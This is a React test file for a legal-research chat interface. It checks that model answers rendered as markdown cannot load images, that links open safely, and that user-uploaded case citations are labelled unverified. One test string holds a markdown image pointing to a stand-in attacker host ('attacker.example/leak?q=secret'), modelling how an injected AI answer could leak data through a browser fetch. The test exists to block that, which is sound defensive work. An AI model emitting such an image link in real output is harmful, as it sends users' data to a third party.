// @vitest-environment jsdom
import { afterEach, describe, expect, it } from 'vitest'
import { cleanup, render, screen } from '@testing-library/react'
import { MemoryRouter } from 'react-router-dom'
import ReactMarkdown from 'react-markdown'
import { SAFE_MARKDOWN } from './markdown'
import { CitationCard } from '@/components/chat/CitationCard'
import type { Citation } from '@/types'

afterEach(cleanup)

describe('SAFE_MARKDOWN', () => {
  it('never renders images, so injected answers cannot make the browser fetch a URL', () => {
    const { container } = render(
      <ReactMarkdown {...SAFE_MARKDOWN}>{'Answer [1]. ![x](https://attacker.example/leak?q=secret)'}</ReactMarkdown>,
    )
    expect(container.querySelector('img')).toBeNull()
    expect(container.innerHTML).not.toContain('attacker.example')
  })

  it('opens links in a new tab without opener or referrer', () => {
    render(<ReactMarkdown {...SAFE_MARKDOWN}>{'[report](https://example.org/r)'}</ReactMarkdown>)
    const a = screen.getByRole('link', { name: 'report' })
    expect(a.getAttribute('target')).toBe('_blank')
    expect(a.getAttribute('rel')).toBe('noopener noreferrer nofollow')
  })

  it('keeps ordinary formatting', () => {
    const { container } = render(<ReactMarkdown {...SAFE_MARKDOWN}>{'**held** that\n\n- one\n- two'}</ReactMarkdown>)
    expect(container.querySelector('strong')?.textContent).toBe('held')
    expect(container.querySelectorAll('li')).toHaveLength(2)
  })
})

const base: Citation = {
  case_id: 'upload_x_1', case_name: 'Arnesh Kumar v. State of Bihar', chunk_id: 'upload_x_1__chunk_16', content: 'text',
  similarity_score: 0.9, rank: 1, page_number: 3, court: null, date: null, acts: null,
}

describe('CitationCard provenance', () => {
  it('labels a user-uploaded copy as not verified', () => {
    render(<MemoryRouter><CitationCard citation={{ ...base, source_type: 'user_upload' }} index={0} /></MemoryRouter>)
    expect(screen.getByText(/Uploaded copy · not verified as an official report/)).toBeTruthy()
  })

  it('shows no upload label for corpus documents', () => {
    render(<MemoryRouter><CitationCard citation={{ ...base, case_id: 'seeded-1973', source_type: 'corpus' }} index={0} /></MemoryRouter>)
    expect(screen.queryByText(/Uploaded copy/)).toBeNull()
  })
})
